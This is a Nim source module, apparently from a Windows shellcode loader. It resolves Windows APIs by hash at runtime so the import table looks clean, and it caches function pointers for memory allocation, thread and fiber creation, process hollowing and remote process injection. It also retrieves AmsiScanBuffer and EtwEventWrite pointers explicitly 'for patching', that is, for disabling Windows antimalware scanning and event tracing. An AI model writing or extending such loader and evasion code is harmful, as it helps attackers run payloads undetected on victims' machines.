#═══════════════════════════════════════════════════════════════
# API HASHING INITIALIZATION
# Runtime API cache, initialization, and convenience getters
#═══════════════════════════════════════════════════════════════

when USE_IAT_HASHING:
  import tables
  import strformat
  # Note: hash_resolver, hash_constants, hash_types are already included in single file
  # No need to import them here - all procs/types/consts are in same namespace

  #═══════════════════════════════════════════════════════════════
  # Global API Cache
  #═══════════════════════════════════════════════════════════════

  var apiCache* {.global.}: Table[uint32, pointer]
  var initialized* {.global.}: bool = false

  #═══════════════════════════════════════════════════════════════
  # Initialization - Pre-resolve Critical APIs
  #═══════════════════════════════════════════════════════════════

  proc initApiHashing*() =
    ## Initialize API hashing by pre-resolving critical APIs
    ## Called at loader startup in executePayload()

    if initialized:
      return  # Already initialized

    when defined(VERBOSE):
      echo "[*] Initializing API hashing..."

    apiCache = initTable[uint32, pointer]()

    # Resolve ONLY essential Memory Management APIs (not all variants)
    when defined(VERBOSE):
      echo "  [*] Resolving essential memory APIs..."

    apiCache[HASH_VirtualAlloc] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualAlloc)
    apiCache[HASH_VirtualProtect] = resolveApiByHash(HASH_KERNEL32, HASH_VirtualProtect)
    apiCache[HASH_CloseHandle] = resolveApiByHash(HASH_KERNEL32, HASH_CloseHandle)
    apiCache[HASH_Sleep] = resolveApiByHash(HASH_KERNEL32, HASH_Sleep)

    # Resolve essential Thread APIs
    when defined(VERBOSE):
      echo "  [*] Resolving thread APIs..."

    apiCache[HASH_CreateThread] = resolveApiByHash(HASH_KERNEL32, HASH_CreateThread)
    apiCache[HASH_WaitForSingleObject] = resolveApiByHash(HASH_KERNEL32, HASH_WaitForSingleObject)

    # Resolve Fiber APIs (only if using fibers)
    when USE_FIBERS or USE_FIBERS_MANUAL:
      when defined(VERBOSE):
        echo "  [*] Resolving fiber APIs..."
      apiCache[HASH_CreateFiber] = resolveApiByHash(HASH_KERNEL32, HASH_CreateFiber)
      apiCache[HASH_ConvertThreadToFiber] = resolveApiByHash(HASH_KERNEL32, HASH_ConvertThreadToFiber)
      apiCache[HASH_SwitchToFiber] = resolveApiByHash(HASH_KERNEL32, HASH_SwitchToFiber)
      apiCache[HASH_DeleteFiber] = resolveApiByHash(HASH_KERNEL32, HASH_DeleteFiber)

    # Resolve Process Hollowing APIs (only if using process hollowing)
    when USE_PROCESS_HOLLOWING:
      when defined(VERBOSE):
        echo "  [*] Resolving process hollowing APIs..."
      apiCache[HASH_NtQueryInformationProcess] = resolveApiByHash(HASH_NTDLL, HASH_NtQueryInformationProcess)

    # Resolve Evasion APIs (only if using AMSI/ETW bypass)
    when USE_AMSI_BYPASS or USE_ETW_BYPASS:
      when defined(VERBOSE):
        echo "  [*] Resolving evasion APIs..."
      when USE_AMSI_BYPASS:
        apiCache[HASH_AmsiScanBuffer] = resolveApiByHash(HASH_AMSI, HASH_AmsiScanBuffer)
      when USE_ETW_BYPASS:
        apiCache[HASH_EtwEventWrite] = resolveApiByHash(HASH_NTDLL, HASH_EtwEventWrite)

    initialized = true

    when defined(VERBOSE):
      echo &"[+] API hashing initialized - Resolved {apiCache.len} essential APIs"
      echo "[+] IAT is clean - APIs resolved dynamically at runtime"

  #═══════════════════════════════════════════════════════════════
  # Convenience Getters - Type-Safe API Access
  #═══════════════════════════════════════════════════════════════

  # Memory Management
  proc getVirtualAlloc*(): VirtualAllocFunc =
    return cast[VirtualAllocFunc](apiCache.getOrDefault(HASH_VirtualAlloc))

  proc getVirtualAllocEx*(): VirtualAllocExFunc =
    return cast[VirtualAllocExFunc](apiCache.getOrDefault(HASH_VirtualAllocEx))

  proc getVirtualFree*(): VirtualFreeFunc =
    return cast[VirtualFreeFunc](apiCache.getOrDefault(HASH_VirtualFree))

  proc getVirtualProtect*(): VirtualProtectFunc =
    return cast[VirtualProtectFunc](apiCache.getOrDefault(HASH_VirtualProtect))

  proc getVirtualProtectEx*(): VirtualProtectExFunc =
    return cast[VirtualProtectExFunc](apiCache.getOrDefault(HASH_VirtualProtectEx))

  proc getVirtualQuery*(): VirtualQueryFunc =
    return cast[VirtualQueryFunc](apiCache.getOrDefault(HASH_VirtualQuery))

  proc getVirtualQueryEx*(): VirtualQueryExFunc =
    return cast[VirtualQueryExFunc](apiCache.getOrDefault(HASH_VirtualQueryEx))

  # Process/Thread
  proc getCreateThread*(): CreateThreadFunc =
    return cast[CreateThreadFunc](apiCache.getOrDefault(HASH_CreateThread))

  proc getCreateRemoteThread*(): CreateRemoteThreadFunc =
    return cast[CreateRemoteThreadFunc](apiCache.getOrDefault(HASH_CreateRemoteThread))

  proc getOpenProcess*(): OpenProcessFunc =
    return cast[OpenProcessFunc](apiCache.getOrDefault(HASH_OpenProcess))

  proc getOpenThread*(): OpenThreadFunc =
    return cast[OpenThreadFunc](apiCache.getOrDefault(HASH_OpenThread))

  proc getTerminateProcess*(): TerminateProcessFunc =
    return cast[TerminateProcessFunc](apiCache.getOrDefault(HASH_TerminateProcess))

  proc getTerminateThread*(): TerminateThreadFunc =
    return cast[TerminateThreadFunc](apiCache.getOrDefault(HASH_TerminateThread))

  proc getSuspendThread*(): SuspendThreadFunc =
    return cast[SuspendThreadFunc](apiCache.getOrDefault(HASH_SuspendThread))

  proc getResumeThread*(): ResumeThreadFunc =
    return cast[ResumeThreadFunc](apiCache.getOrDefault(HASH_ResumeThread))

  proc getGetThreadContext*(): GetThreadContextFunc =
    return cast[GetThreadContextFunc](apiCache.getOrDefault(HASH_GetThreadContext))

  proc getSetThreadContext*(): SetThreadContextFunc =
    return cast[SetThreadContextFunc](apiCache.getOrDefault(HASH_SetThreadContext))

  proc getQueueUserAPC*(): QueueUserAPCFunc =
    return cast[QueueUserAPCFunc](apiCache.getOrDefault(HASH_QueueUserAPC))

  proc getWaitForSingleObject*(): WaitForSingleObjectFunc =
    return cast[WaitForSingleObjectFunc](apiCache.getOrDefault(HASH_WaitForSingleObject))

  proc getCreateProcessA*(): CreateProcessAFunc =
    return cast[CreateProcessAFunc](apiCache.getOrDefault(HASH_CreateProcessA))

  # Dynamic Loading
  proc getLoadLibraryA*(): LoadLibraryAFunc =
    return cast[LoadLibraryAFunc](apiCache.getOrDefault(HASH_LoadLibraryA))

  proc getLoadLibraryW*(): LoadLibraryWFunc =
    return cast[LoadLibraryWFunc](apiCache.getOrDefault(HASH_LoadLibraryW))

  proc getGetProcAddress*(): GetProcAddressFunc =
    return cast[GetProcAddressFunc](apiCache.getOrDefault(HASH_GetProcAddress))

  proc getGetModuleHandleA*(): GetModuleHandleAFunc =
    return cast[GetModuleHandleAFunc](apiCache.getOrDefault(HASH_GetModuleHandleA))

  proc getGetModuleHandleW*(): GetModuleHandleWFunc =
    return cast[GetModuleHandleWFunc](apiCache.getOrDefault(HASH_GetModuleHandleW))

  proc getFreeLibrary*(): FreeLibraryFunc =
    return cast[FreeLibraryFunc](apiCache.getOrDefault(HASH_FreeLibrary))

  # Memory Operations
  proc getWriteProcessMemory*(): WriteProcessMemoryFunc =
    return cast[WriteProcessMemoryFunc](apiCache.getOrDefault(HASH_WriteProcessMemory))

  proc getReadProcessMemory*(): ReadProcessMemoryFunc =
    return cast[ReadProcessMemoryFunc](apiCache.getOrDefault(HASH_ReadProcessMemory))

  proc getRtlMoveMemory*(): RtlMoveMemoryFunc =
    return cast[RtlMoveMemoryFunc](apiCache.getOrDefault(HASH_RtlMoveMemory))

  proc getRtlCopyMemory*(): RtlCopyMemoryFunc =
    return cast[RtlCopyMemoryFunc](apiCache.getOrDefault(HASH_RtlCopyMemory))

  proc getRtlZeroMemory*(): RtlZeroMemoryFunc =
    return cast[RtlZeroMemoryFunc](apiCache.getOrDefault(HASH_RtlZeroMemory))

  # Fibers
  proc getCreateFiber*(): CreateFiberFunc =
    return cast[CreateFiberFunc](apiCache.getOrDefault(HASH_CreateFiber))

  proc getConvertThreadToFiber*(): ConvertThreadToFiberFunc =
    return cast[ConvertThreadToFiberFunc](apiCache.getOrDefault(HASH_ConvertThreadToFiber))

  proc getSwitchToFiber*(): SwitchToFiberFunc =
    return cast[SwitchToFiberFunc](apiCache.getOrDefault(HASH_SwitchToFiber))

  proc getDeleteFiber*(): DeleteFiberFunc =
    return cast[DeleteFiberFunc](apiCache.getOrDefault(HASH_DeleteFiber))

  # Debugging
  proc getIsDebuggerPresent*(): IsDebuggerPresentFunc =
    return cast[IsDebuggerPresentFunc](apiCache.getOrDefault(HASH_IsDebuggerPresent))

  proc getCheckRemoteDebuggerPresent*(): CheckRemoteDebuggerPresentFunc =
    return cast[CheckRemoteDebuggerPresentFunc](apiCache.getOrDefault(HASH_CheckRemoteDebuggerPresent))

  # Handle/Object
  proc getCloseHandle*(): CloseHandleFunc =
    return cast[CloseHandleFunc](apiCache.getOrDefault(HASH_CloseHandle))

  proc getDuplicateHandle*(): DuplicateHandleFunc =
    return cast[DuplicateHandleFunc](apiCache.getOrDefault(HASH_DuplicateHandle))

  # Utilities
  proc getGetLastError*(): GetLastErrorFunc =
    return cast[GetLastErrorFunc](apiCache.getOrDefault(HASH_GetLastError))

  proc getSleep*(): SleepFunc =
    return cast[SleepFunc](apiCache.getOrDefault(HASH_Sleep))

  proc getFlushInstructionCache*(): FlushInstructionCacheFunc =
    return cast[FlushInstructionCacheFunc](apiCache.getOrDefault(HASH_FlushInstructionCache))

  # Evasion (AMSI, ETW) - return raw pointers for patching
  proc getAmsiScanBuffer*(): pointer =
    return apiCache.getOrDefault(HASH_AmsiScanBuffer)

  proc getEtwEventWrite*(): pointer =
    return apiCache.getOrDefault(HASH_EtwEventWrite)

  # Query/Information APIs - return raw pointers for casting
  proc getNtQueryInformationProcess*(): pointer =
    return apiCache.getOrDefault(HASH_NtQueryInformationProcess)

else:
  # When IAT hashing is disabled, provide stub
  proc initApiHashing*() = discard
